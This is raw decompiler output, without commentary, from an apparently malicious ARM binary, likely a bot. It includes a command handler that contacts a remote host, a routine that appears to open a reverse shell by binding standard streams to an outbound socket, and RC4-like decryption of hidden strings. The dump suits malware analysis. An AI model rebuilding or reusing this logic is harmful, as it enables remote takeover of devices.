    uVar8 = DAT_000872cc ^ DAT_000872bc;
    DAT_000872c8 = uVar7 ^ DAT_000872c0 << 0x11;
    uVar5 = DAT_000872c0 ^ DAT_000872d0;
    uVar6 = DAT_000872c4 ^ DAT_000872d4;
    DAT_000872cc = uVar8 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
    bVar9 = CARRY4(DAT_000872d0,DAT_000872b8);
    iVar4 = DAT_000872d0 + DAT_000872b8;
    iVar1 = DAT_000872d4 + DAT_000872bc;
    DAT_000872b8 = uVar5 ^ DAT_000872b8;
    DAT_000872bc = uVar6 ^ DAT_000872bc;
    DAT_000872c0 = uVar7 ^ DAT_000872c0;
    DAT_000872c4 = uVar8 ^ DAT_000872c4;
    DAT_000872d0 = uVar6 << 0xd | uVar5 >> 0x13;
    DAT_000872d4 = uVar5 << 0xd | uVar6 >> 0x13;
    FUN_00037550(iVar4,iVar1 + (uint)bVar9,local_2c,0);
    *param_1 = *(undefined4 *)(iVar2 + extraout_r2 * 4);
  }
  else if (local_30 == 0) {
    return iVar3 == 0;
  }
  thunk_FUN_0005b784(iVar2);
  return iVar3 == 0;
}


// ---------------------------------------------------------
// Function: FUN_00038d28 @ 00038d28
// ---------------------------------------------------------

void FUN_00038d28(undefined4 *param_1)

{
  char cVar1;
  undefined2 uVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  int iVar6;
  int iVar7;
  undefined4 *puVar8;
  char *pcVar9;
  undefined4 *puVar10;
  undefined4 uVar11;
  uint uVar12;
  int iVar13;
  undefined4 *puVar14;
  char *pcVar15;
  undefined4 local_134;
  undefined4 local_130;
  undefined4 local_12c;
  undefined4 local_128;
  undefined4 local_124;
  uint local_30;
  undefined4 local_2c;
  undefined4 local_28;
  
  uVar2 = *(undefined2 *)(param_1 + 1);
  uVar11 = *param_1;
  iVar3 = FUN_0005ddb4(2,1,0);
  iVar13 = -1;
  if (iVar3 < 0) goto LAB_00039004;
  local_124 = 0;
  local_128 = 0;
  local_130 = CONCAT22(local_130._2_2_,2);
  uVar2 = FUN_0005db10(uVar2);
  local_130 = CONCAT22(uVar2,(undefined2)local_130);
  local_12c = uVar11;
  iVar4 = FUN_0005da54(iVar3,&local_130);
  if (iVar4 < 0) goto LAB_00039004;
  uVar5 = FUN_0005db08(param_1[2]);
  local_130 = uVar5 << 0x18 | (uVar5 >> 8 & 0xff) << 0x10 | (uVar5 >> 0x10 & 0xff) << 8 |
              uVar5 >> 0x18;
  iVar4 = FUN_0005dc50(iVar3,&local_130,4);
  iVar13 = iVar3;
  if (iVar4 < 1) goto LAB_00039004;
  local_2c = 0;
  iVar4 = FUN_000639c4(iVar3,&local_2c,4);
  if (((iVar4 < 1) || (iVar4 = FUN_0005dbe0(local_2c), iVar4 - 0x2001U < 0xffffe000)) ||
     (iVar6 = thunk_FUN_0005c234(iVar4), iVar6 == 0)) goto LAB_00039004;
  iVar7 = FUN_000639c4(iVar3,iVar6,iVar4);
  if ((iVar7 == iVar4) &&
     (puVar8 = (undefined4 *)thunk_FUN_0005c234(0xc), puVar8 != (undefined4 *)0x0)) {
    puVar8[2] = iVar4;
    *puVar8 = 0;
    pcVar9 = (char *)thunk_FUN_0005c234(iVar4);
    puVar8[1] = pcVar9;
    if (pcVar9 != (char *)0x0) {
      FUN_00036ff0(pcVar9,iVar6,iVar4);
      uVar5 = iVar4 - 1;
      pcVar15 = pcVar9 + 1;
      cVar1 = *pcVar9;
      puVar8[2] = uVar5;
      *puVar8 = pcVar15;
      if (uVar5 < 2) {
        uVar12 = 0;
        local_134 = 0;
      }
      else {
        uVar2 = *(undefined2 *)(pcVar9 + 1);
        uVar5 = iVar4 - 3;
        pcVar15 = pcVar9 + 3;
        puVar8[2] = uVar5;
        *puVar8 = pcVar15;
        local_134 = FUN_0005dbe8(uVar2);
        if (uVar5 < 2) {
          uVar12 = 0;
        }
        else {
          uVar2 = *(undefined2 *)(pcVar9 + 3);
          uVar5 = iVar4 - 5;
          pcVar15 = pcVar9 + 5;
          puVar8[2] = uVar5;
          *puVar8 = pcVar15;
          uVar12 = FUN_0005dbe8(uVar2);
        }
      }
      puVar14 = (undefined4 *)0x0;
      if (0x1fff < uVar12) {
        uVar12 = 0x2000;
      }
      if (cVar1 == '\x01') {
        uVar11 = 0;
        if (3 < uVar5) {
          uVar11 = *(undefined4 *)pcVar15;
          puVar8[2] = uVar5 - 4;
          *puVar8 = pcVar15 + 4;
          uVar11 = FUN_0005dbe0(uVar11);
        }
        local_28 = FUN_0005db08(uVar11);
LAB_00038f90:
        puVar10 = (undefined4 *)thunk_FUN_0005c234(uVar12);
        puVar14 = (undefined4 *)0x0;
        if ((puVar10 != (undefined4 *)0x0) &&
           (iVar4 = FUN_00038ba0(local_28,local_134), puVar14 = puVar10, -1 < iVar4)) {
          FUN_00038a50(iVar3,iVar4,puVar10,uVar12);
        }
      }
      else if (cVar1 == '\x02') {
        local_30 = 0;
        iVar4 = FUN_00039014(puVar8,&local_30);
        uVar5 = local_30;
        if ((iVar4 != 0) && (local_30 < 0x100)) {
          FUN_00036ff0(&local_130,iVar4,local_30);
          *(undefined1 *)((int)&local_130 + uVar5) = 0;
          iVar4 = FUN_00038c20(&local_28,&local_130);
          if (iVar4 != 0) goto LAB_00038f90;
        }
      }
      thunk_FUN_0005b784(puVar8[1]);
      thunk_FUN_0005b784(puVar8);
      puVar8 = puVar14;
      if (puVar14 == (undefined4 *)0x0) goto LAB_00038ff8;
    }
    thunk_FUN_0005b784(puVar8);
  }
LAB_00038ff8:
  thunk_FUN_0005b784(iVar6);
LAB_00039004:
  FUN_00063784(iVar13);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00039014 @ 00039014
// ---------------------------------------------------------

undefined4 * FUN_00039014(int *param_1,uint *param_2)

{
  undefined4 uVar1;
  uint uVar2;
  uint uVar3;
  undefined4 *puVar4;
  undefined4 *puVar5;
  
  puVar4 = (undefined4 *)0x0;
  if (3 < (uint)param_1[2]) {
    uVar3 = param_1[2] - 4;
    puVar5 = (undefined4 *)*param_1 + 1;
    uVar1 = *(undefined4 *)*param_1;
    param_1[2] = uVar3;
    *param_1 = (int)puVar5;
    uVar2 = FUN_0005dbe0(uVar1);
    if (uVar2 <= uVar3) {
      *param_1 = (int)puVar5 + uVar2;
      param_1[2] = uVar3 - uVar2;
      puVar4 = puVar5;
      if (param_2 != (uint *)0x0) {
        *param_2 = uVar2;
      }
    }
  }
  return puVar4;
}


// ---------------------------------------------------------
// Function: FUN_00039074 @ 00039074
// ---------------------------------------------------------

void FUN_00039074(undefined4 param_1,undefined4 *param_2)

{
  undefined2 uVar1;
  int iVar2;
  uint uVar3;
  undefined4 uVar4;
  uint uVar5;
  undefined4 *puVar6;
  undefined4 local_2c;
  undefined2 local_28;
  undefined4 local_24;
  
  if (param_2 == (undefined4 *)0x0) {
    uVar1 = 0;
    local_2c = FUN_0005db08(0);
    local_24 = local_2c;
  }
  else {
    uVar5 = param_2[2];
    if (uVar5 < 4) {
      uVar4 = 0;
      local_24 = FUN_0005db08(0);
      uVar3 = uVar5;
    }
    else {
      puVar6 = (undefined4 *)*param_2;
      uVar3 = uVar5 - 4;
      uVar4 = *puVar6;
      param_2[2] = uVar3;
      *param_2 = puVar6 + 1;
      FUN_0005dbe0(uVar4);
      local_24 = FUN_0005db08();
      uVar4 = 0;
      if (3 < uVar3) {
        uVar4 = puVar6[1];
        uVar3 = uVar5 - 8;
        param_2[2] = uVar3;
        *param_2 = puVar6 + 2;
        uVar4 = FUN_0005dbe0(uVar4);
      }
    }
    local_2c = FUN_0005db08(uVar4);
    uVar1 = 0;
    if (1 < uVar3) {
      uVar1 = *(undefined2 *)*param_2;
      param_2[2] = uVar3 - 2;
      *param_2 = (undefined2 *)*param_2 + 1;
      uVar1 = FUN_0005dbe8(uVar1);
    }
  }
  local_28 = uVar1;
  iVar2 = FUN_0005df3c();
  if (iVar2 != 0) {
    return;
  }
  FUN_00038d28(&local_2c);
  FUN_0005b1f4(0);
  FUN_00060e90();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_0003917c @ 0003917c
// ---------------------------------------------------------

void FUN_0003917c(int param_1)

{
  ushort uVar1;
  undefined4 *puVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  
  uVar1 = *(ushort *)(param_1 + 0x6e);
  if (uVar1 != 0) {
    uVar3 = *(undefined4 *)(param_1 + 0x68);
    puVar2 = (undefined4 *)thunk_FUN_0005c234(uVar1);
    if (puVar2 == (undefined4 *)0x0) {
      return;
    }
    FUN_00036ff0(puVar2,uVar3,uVar1);
    if (uVar1 < 6) {
      thunk_FUN_0005b784(puVar2);
      return;
    }
    uVar4 = *puVar2;
    uVar3 = 0;
    if ((uVar1 & 0xfffe) != 4) {
      uVar3 = FUN_0005dbe8(*(undefined2 *)(puVar2 + 1));
    }
    thunk_FUN_0005b784(puVar2);
    if (0 < DAT_00083b40) {
      FUN_0005e5dc();
      DAT_00083b40 = -1;
    }
    DAT_00083b40 = FUN_0005df3c();
    if (DAT_00083b40 == 0) {
      uVar4 = FUN_0005dbe0(uVar4);
      FUN_0003923c(uVar4,uVar3);
      FUN_0005b1f4(0);
      FUN_00060e90();
      software_interrupt(0);
      do {
        software_interrupt(0);
      } while( true );
    }
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_0003923c @ 0003923c
// ---------------------------------------------------------

void FUN_0003923c(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  int *piVar4;
  int iVar5;
  undefined4 uVar6;
  undefined4 local_458;
  int local_454 [256];
  int local_54;
  uint local_50;
  undefined4 local_4c;
  uint local_48;
  undefined4 local_44;
  undefined4 local_40;
  int local_3c [2];
  undefined2 local_34;
  undefined2 local_32;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  
  iVar1 = FUN_0005ddb4(2,1,0);
  if (-1 < iVar1) {
    local_34 = 2;
    local_32 = FUN_0005db10(param_2);
    local_30 = FUN_0005db08(param_1);
    local_28 = 0;
    local_2c = 0;
    uVar2 = FUN_0005b224(iVar1,3,0);
    iVar3 = FUN_0005b224(iVar1,4,uVar2 | 0x800);
    if ((iVar3 != -1 && iVar3 + 1 < 0 == SCARRY4(iVar3,1)) &&
       ((iVar3 = FUN_0005da54(iVar1,&local_34), iVar3 != -1 && iVar3 + 1 < 0 == SCARRY4(iVar3,1) ||
        (piVar4 = (int *)FUN_0005b1c0(), *piVar4 == 0x73)))) {
      local_3c[1] = 4;
      local_3c[0] = iVar1;
      iVar3 = FUN_0005e40c(local_3c,1,10000);
      if (0 < iVar3) {
        local_454[0] = 0;
        local_54 = 4;
        iVar3 = FUN_0005dabc(iVar1,local_454,&local_54);
        if ((((-1 < iVar3) && (local_454[0] == 0)) &&
            (iVar3 = FUN_00063ae8(iVar1,"\r\n",2), iVar3 == 2)) &&
           (iVar3 = FUN_0005d7c4(&local_40,&local_44),
           iVar3 != -1 && iVar3 + 1 < 0 == SCARRY4(iVar3,1))) {
          iVar3 = FUN_0005df3c();
          if (iVar3 == -1 || iVar3 + 1 < 0 != SCARRY4(iVar3,1)) {
            FUN_00063784(local_40);
          }
          else {
            if (iVar3 == 0) {
              FUN_00063784(local_40);
              FUN_00063a28();
              FUN_0005d544(local_44,0x540e,0);
              FUN_000637c8(local_44,0);
              FUN_000637c8(local_44,1);
              FUN_000637c8(local_44,2);
              FUN_00063784(local_44);
              FUN_00063784(iVar1);
              piVar4 = (int *)FUN_0003a068(6);
              if (piVar4 == (int *)0x0) {
                software_interrupt(0);
                do {
                  software_interrupt(0);
                } while( true );
              }
              if (0 < piVar4[1]) {
                iVar1 = 0;
                do {
                  iVar3 = FUN_0006375c(*(undefined4 *)(*piVar4 + iVar1 * 4),1);
                  if (iVar3 == 0) {
                    uVar6 = *(undefined4 *)(*piVar4 + iVar1 * 4);
                    FUN_0005de28(uVar6,uVar6,0);
                    break;
                  }
                  iVar1 = iVar1 + 1;
                } while (iVar1 < piVar4[1]);
              }
              FUN_00052268(piVar4);
              FUN_0005b1f4(1);
              FUN_00060e90();
              software_interrupt(0);
              do {
                software_interrupt(0);
              } while( true );
            }
            FUN_00063784(local_44);
            uVar2 = FUN_0005b224(local_40,3,0);
            FUN_0005b224(local_40,4,uVar2 | 0x800);
            uVar2 = FUN_0005b224(iVar1,3,0);
            FUN_0005b224(iVar1,4,uVar2 | 0x800);
            local_458 = 0;
            local_48 = 1;
            local_4c = local_40;
            local_50 = 1;
            local_54 = iVar1;
            do {
              while( true ) {
                iVar5 = FUN_0005e3d4(iVar3,&local_458);
                local_44 = local_40;
                if (iVar5 == iVar3) goto LAB_000394e4;
                iVar5 = FUN_0005e40c(&local_54,2,1000);
                if (iVar5 == -1 || iVar5 + 1 < 0 != SCARRY4(iVar5,1)) break;
                if ((iVar5 != 0) &&
                   ((((local_50 & 0x10000) != 0 &&
                     ((iVar5 = FUN_000639c4(iVar1,local_454,0x400), iVar5 < 1 ||
                      (iVar5 = FUN_00063ae8(local_40,local_454,iVar5), iVar5 < 1)))) ||
                    (((local_48 & 0x10000) != 0 &&
                     ((iVar5 = FUN_000639c4(local_40,local_454,0x400), iVar5 < 1 ||
                      (iVar5 = FUN_00063ae8(iVar1,local_454,iVar5), iVar5 < 1))))))))
                goto LAB_000394e4;
              }
              piVar4 = (int *)FUN_0005b1c0();
            } while (*piVar4 == 4);
          }
LAB_000394e4:
          FUN_00063784(local_44);
        }
      }
    }
    FUN_00063784(iVar1);
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_000395e0 @ 000395e0
// ---------------------------------------------------------

void FUN_000395e0(undefined8 *param_1)

{
  byte bVar1;
  undefined1 uVar2;
  undefined8 uVar3;
  undefined8 uVar4;
  undefined8 uVar5;
  undefined8 uVar6;
  undefined8 uVar7;
  undefined8 uVar8;
  undefined8 uVar9;
  undefined8 uVar10;
  undefined8 uVar11;
  undefined8 uVar12;
  undefined8 uVar13;
  undefined8 uVar14;
  undefined8 uVar15;
  undefined8 uVar16;
  undefined8 uVar17;
  undefined8 uVar18;
  undefined8 uVar19;
  undefined8 uVar20;
  undefined8 uVar21;
  uint uVar22;
  uint uVar23;
  uint uVar24;
  int iVar25;
  uint uVar26;
  uint uVar27;
  
  uVar21 = DAT_00039948;
  uVar20 = DAT_00039940;
  uVar19 = DAT_00039938;
  uVar18 = DAT_00039930;
  uVar17 = DAT_00039928;
  uVar16 = DAT_00039920;
  uVar15 = DAT_00039918;
  uVar14 = DAT_00039910;
  uVar13 = DAT_00039908;
  uVar12 = DAT_00039900;
  uVar11 = DAT_000398f8;
  uVar10 = DAT_000398f0;
  uVar9 = DAT_000398e8;
  uVar8 = DAT_000398e0;
  uVar7 = DAT_000398d8;
  uVar6 = DAT_000398d0;
  uVar5 = DAT_000398c8;
  uVar4 = DAT_000398c0;
  uVar3 = DAT_000398b8;
  *param_1 = DAT_000398b0;
  param_1[1] = uVar3;
  param_1[2] = uVar4;
  param_1[3] = uVar5;
  uVar4 = DAT_00039958;
  uVar3 = DAT_00039950;
  param_1[4] = uVar6;
  param_1[5] = uVar7;
  uVar6 = DAT_00039968;
  uVar5 = DAT_00039960;
  param_1[6] = uVar8;
  param_1[7] = uVar9;
  uVar8 = DAT_00039978;
  uVar7 = DAT_00039970;
  param_1[8] = uVar10;
  param_1[9] = uVar11;
  uVar10 = DAT_00039988;
  uVar9 = DAT_00039980;
  param_1[10] = uVar12;
  param_1[0xb] = uVar13;
  uVar12 = DAT_00039998;
  uVar11 = DAT_00039990;
  param_1[0xc] = uVar14;
  param_1[0xd] = uVar15;
  uVar14 = DAT_000399a8;
  uVar13 = DAT_000399a0;
  param_1[0xe] = uVar16;
  param_1[0xf] = uVar17;
  param_1[0x10] = uVar18;
  param_1[0x11] = uVar19;
  param_1[0x12] = uVar20;
  param_1[0x13] = uVar21;
  param_1[0x14] = uVar3;
  param_1[0x15] = uVar4;
  param_1[0x16] = uVar5;
  param_1[0x17] = uVar6;
  param_1[0x18] = uVar7;
  param_1[0x19] = uVar8;
  param_1[0x1a] = uVar9;
  param_1[0x1b] = uVar10;
  param_1[0x1c] = uVar11;
  param_1[0x1d] = uVar12;
  uVar4 = DAT_000399b8;
  uVar3 = DAT_000399b0;
  uVar23 = 0;
  param_1[0x1e] = uVar13;
  param_1[0x1f] = uVar14;
  param_1[0x20] = uVar3;
  param_1[0x21] = uVar4;
  uVar22 = 0;
  do {
    bVar1 = *(byte *)((int)param_1 + uVar23);
    uVar22 = uVar22 + bVar1 +
             (*(uint *)((int)param_1 + (uVar23 & 3) * 4 + 0x100) >> (uVar23 & 0x1f)) & 0xff;
    *(undefined1 *)((int)param_1 + uVar23) = *(undefined1 *)((int)param_1 + uVar22);
    uVar23 = uVar23 + 1;
    *(byte *)((int)param_1 + uVar22) = bVar1;
  } while (uVar23 != 0x100);
  uVar23 = 0xe0a4cbd6;
  uVar24 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + uVar24);
    uVar26 = (uint)bVar1 ^ *(uint *)((int)param_1 + (uVar24 & 3) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar26;
    *(undefined1 *)((int)param_1 + uVar24) = uVar2;
    uVar22 = uVar26 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + uVar24) = *(undefined1 *)((int)param_1 + uVar22);
    uVar24 = uVar24 + 1;
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
  } while (uVar24 != 0x100);
  uVar24 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + uVar24);
    uVar27 = uVar24 + 1;
    uVar26 = (uint)bVar1 ^ *(uint *)((int)param_1 + (uVar27 & 3) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar26;
    *(undefined1 *)((int)param_1 + uVar24) = uVar2;
    uVar22 = uVar26 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + uVar24) = *(undefined1 *)((int)param_1 + uVar22);
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
    uVar24 = uVar27;
  } while (uVar27 != 0x100);
  uVar24 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + uVar24);
    uVar26 = (uint)bVar1 ^ *(uint *)((int)param_1 + (uVar24 & 3 ^ 2) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar26;
    *(undefined1 *)((int)param_1 + uVar24) = uVar2;
    uVar22 = uVar26 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + uVar24) = *(undefined1 *)((int)param_1 + uVar22);
    uVar24 = uVar24 + 1;
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
  } while (uVar24 != 0x100);
  iVar25 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + iVar25);
    uVar24 = (uint)bVar1 ^ *(uint *)((int)param_1 + (iVar25 - 1U & 3) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar24;
    *(undefined1 *)((int)param_1 + iVar25) = uVar2;
    uVar22 = uVar24 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + iVar25) = *(undefined1 *)((int)param_1 + uVar22);
    iVar25 = iVar25 + 1;
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
  } while (iVar25 != 0x100);
  uVar24 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + uVar24);
    uVar26 = (uint)bVar1 ^ *(uint *)((int)param_1 + (uVar24 & 3) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar26;
    *(undefined1 *)((int)param_1 + uVar24) = uVar2;
    uVar22 = uVar26 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + uVar24) = *(undefined1 *)((int)param_1 + uVar22);
    uVar24 = uVar24 + 1;
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
  } while (uVar24 != 0x100);
  return;
}


// ---------------------------------------------------------
// Function: FUN_000399c0 @ 000399c0
// ---------------------------------------------------------

void FUN_000399c0(int param_1,undefined4 param_2)

{
  thunk_FUN_0005b784(param_2);
  thunk_FUN_0005b784(*(undefined4 *)(param_1 + 4));
  thunk_FUN_0005b784(param_1);
  return;
}


// ---------------------------------------------------------
// Function: FUN_000399e4 @ 000399e4
// ---------------------------------------------------------

void FUN_000399e4(int param_1)

{
  short sVar1;
  byte bVar2;
  byte bVar3;
  uint uVar4;
  uint uVar5;
  char *pcVar6;
  uint uVar7;
  int iVar8;
  byte bVar9;
  undefined4 *puVar10;
  char cVar11;
  byte *pbVar12;
  uint uVar13;
  undefined1 auStack_238 [272];
  byte abStack_128 [260];
  
  iVar8 = DAT_0008723c;
  pcVar6 = (char *)(DAT_0008723c + param_1 * 8 + 6);
  if (*pcVar6 != '\0') {
    return;
  }
  FUN_00039b20(auStack_238);
  puVar10 = (undefined4 *)(iVar8 + param_1 * 8);
  pbVar12 = (byte *)*puVar10;
  uVar13 = (uint)*(ushort *)(puVar10 + 1);
  FUN_00036ff0(abStack_128,auStack_238,0x100);
  if (uVar13 != 0) {
    iVar8 = 0;
    bVar9 = 0;
    cVar11 = '\0';
    uVar4 = 1;
    do {
      iVar8 = (iVar8 + 1) % 0x100;
      bVar2 = abStack_128[iVar8];
      bVar9 = bVar2 + bVar9;
      sVar1 = (short)iVar8 + (ushort)bVar9;
      sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
      bVar3 = abStack_128[sVar1];
      abStack_128[iVar8] = abStack_128[bVar9];
      cVar11 = bVar3 + cVar11;
      abStack_128[bVar9] = bVar2;
      uVar5 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
      if (-1 < (int)uVar4) {
        uVar5 = uVar4 >> 0x1f | uVar4 << 1;
      }
      uVar4 = uVar5;
      uVar13 = uVar13 - 1;
      uVar5 = abStack_128
              [(uint)abStack_128[(byte)(cVar11 + bVar9)] + (uint)abStack_128[sVar1] & 0xff] ^ uVar4;
      uVar7 = uVar5 & 0xff;
      *pbVar12 = *pbVar12 ^ (byte)(uVar7 >> 4) ^ ((byte)(uVar5 << 3) | (byte)(uVar7 >> 5));
      pbVar12 = pbVar12 + 1;
    } while (uVar13 != 0);
  }
  *pcVar6 = '\x01';
  return;
}


// ---------------------------------------------------------
// Function: FUN_00039b20 @ 00039b20
// ---------------------------------------------------------

void FUN_00039b20(undefined8 *param_1)

{
  byte bVar1;
  undefined1 uVar2;
  undefined8 uVar3;
  undefined8 uVar4;
  undefined8 uVar5;
  undefined8 uVar6;
  undefined8 uVar7;
  undefined8 uVar8;
  undefined8 uVar9;
  undefined8 uVar10;
  undefined8 uVar11;
  undefined8 uVar12;
  undefined8 uVar13;
  undefined8 uVar14;
  undefined8 uVar15;
  undefined8 uVar16;
  undefined8 uVar17;
  undefined8 uVar18;
  undefined8 uVar19;
  undefined8 uVar20;
  undefined8 uVar21;
  uint uVar22;
  uint uVar23;
  uint uVar24;
  int iVar25;
  uint uVar26;
  uint uVar27;
  
  uVar21 = DAT_00039e88;
  uVar20 = DAT_00039e80;
  uVar19 = DAT_00039e78;
  uVar18 = DAT_00039e70;
  uVar17 = DAT_00039e68;
  uVar16 = DAT_00039e60;
  uVar15 = DAT_00039e58;
  uVar14 = DAT_00039e50;
  uVar13 = DAT_00039e48;
  uVar12 = DAT_00039e40;
  uVar11 = DAT_00039e38;
  uVar10 = DAT_00039e30;
  uVar9 = DAT_00039e28;
  uVar8 = DAT_00039e20;
  uVar7 = DAT_00039e18;
  uVar6 = DAT_00039e10;
  uVar5 = DAT_00039e08;
  uVar4 = DAT_00039e00;
  uVar3 = DAT_00039df8;
  *param_1 = DAT_00039df0;
  param_1[1] = uVar3;
  param_1[2] = uVar4;
  param_1[3] = uVar5;
  uVar4 = DAT_00039e98;
  uVar3 = DAT_00039e90;
  param_1[4] = uVar6;
  param_1[5] = uVar7;
  uVar6 = DAT_00039ea8;
  uVar5 = DAT_00039ea0;
  param_1[6] = uVar8;
  param_1[7] = uVar9;
  uVar8 = DAT_00039eb8;
  uVar7 = DAT_00039eb0;
  param_1[8] = uVar10;
  param_1[9] = uVar11;
  uVar10 = DAT_00039ec8;
  uVar9 = DAT_00039ec0;
  param_1[10] = uVar12;
  param_1[0xb] = uVar13;
  uVar12 = DAT_00039ed8;
  uVar11 = DAT_00039ed0;
  param_1[0xc] = uVar14;
  param_1[0xd] = uVar15;
  uVar14 = DAT_00039ee8;
  uVar13 = DAT_00039ee0;
  param_1[0xe] = uVar16;
  param_1[0xf] = uVar17;
  param_1[0x10] = uVar18;
  param_1[0x11] = uVar19;
  param_1[0x12] = uVar20;
  param_1[0x13] = uVar21;
  param_1[0x14] = uVar3;
  param_1[0x15] = uVar4;
  param_1[0x16] = uVar5;
  param_1[0x17] = uVar6;
  param_1[0x18] = uVar7;
  param_1[0x19] = uVar8;
  param_1[0x1a] = uVar9;
  param_1[0x1b] = uVar10;
  param_1[0x1c] = uVar11;
  param_1[0x1d] = uVar12;
  uVar4 = DAT_00039ef8;
  uVar3 = DAT_00039ef0;
  uVar23 = 0;
  param_1[0x1e] = uVar13;
  param_1[0x1f] = uVar14;
  param_1[0x20] = uVar3;
  param_1[0x21] = uVar4;
  uVar22 = 0;
  do {
    bVar1 = *(byte *)((int)param_1 + uVar23);
    uVar22 = uVar22 + bVar1 +
             (*(uint *)((int)param_1 + (uVar23 & 3) * 4 + 0x100) >> (uVar23 & 0x1f)) & 0xff;
    *(undefined1 *)((int)param_1 + uVar23) = *(undefined1 *)((int)param_1 + uVar22);
    uVar23 = uVar23 + 1;
    *(byte *)((int)param_1 + uVar22) = bVar1;
  } while (uVar23 != 0x100);
  uVar23 = 0xe0a4cbd6;
  uVar24 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + uVar24);
    uVar26 = (uint)bVar1 ^ *(uint *)((int)param_1 + (uVar24 & 3) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar26;
    *(undefined1 *)((int)param_1 + uVar24) = uVar2;
    uVar22 = uVar26 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + uVar24) = *(undefined1 *)((int)param_1 + uVar22);
    uVar24 = uVar24 + 1;
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
  } while (uVar24 != 0x100);
  uVar24 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + uVar24);
    uVar27 = uVar24 + 1;
    uVar26 = (uint)bVar1 ^ *(uint *)((int)param_1 + (uVar27 & 3) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar26;
    *(undefined1 *)((int)param_1 + uVar24) = uVar2;
    uVar22 = uVar26 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + uVar24) = *(undefined1 *)((int)param_1 + uVar22);
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
    uVar24 = uVar27;
  } while (uVar27 != 0x100);
  uVar24 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + uVar24);
    uVar26 = (uint)bVar1 ^ *(uint *)((int)param_1 + (uVar24 & 3 ^ 2) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar26;
    *(undefined1 *)((int)param_1 + uVar24) = uVar2;
    uVar22 = uVar26 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + uVar24) = *(undefined1 *)((int)param_1 + uVar22);
    uVar24 = uVar24 + 1;
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
  } while (uVar24 != 0x100);
  iVar25 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + iVar25);
    uVar24 = (uint)bVar1 ^ *(uint *)((int)param_1 + (iVar25 - 1U & 3) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar24;
    *(undefined1 *)((int)param_1 + iVar25) = uVar2;
    uVar22 = uVar24 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + iVar25) = *(undefined1 *)((int)param_1 + uVar22);
    iVar25 = iVar25 + 1;
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
  } while (iVar25 != 0x100);
  uVar24 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + uVar24);
    uVar26 = (uint)bVar1 ^ *(uint *)((int)param_1 + (uVar24 & 3) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar26;
    *(undefined1 *)((int)param_1 + uVar24) = uVar2;
    uVar22 = uVar26 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + uVar24) = *(undefined1 *)((int)param_1 + uVar22);
    uVar24 = uVar24 + 1;
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
  } while (uVar24 != 0x100);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00039f00 @ 00039f00
// ---------------------------------------------------------

undefined4 FUN_00039f00(int param_1,uint *param_2)

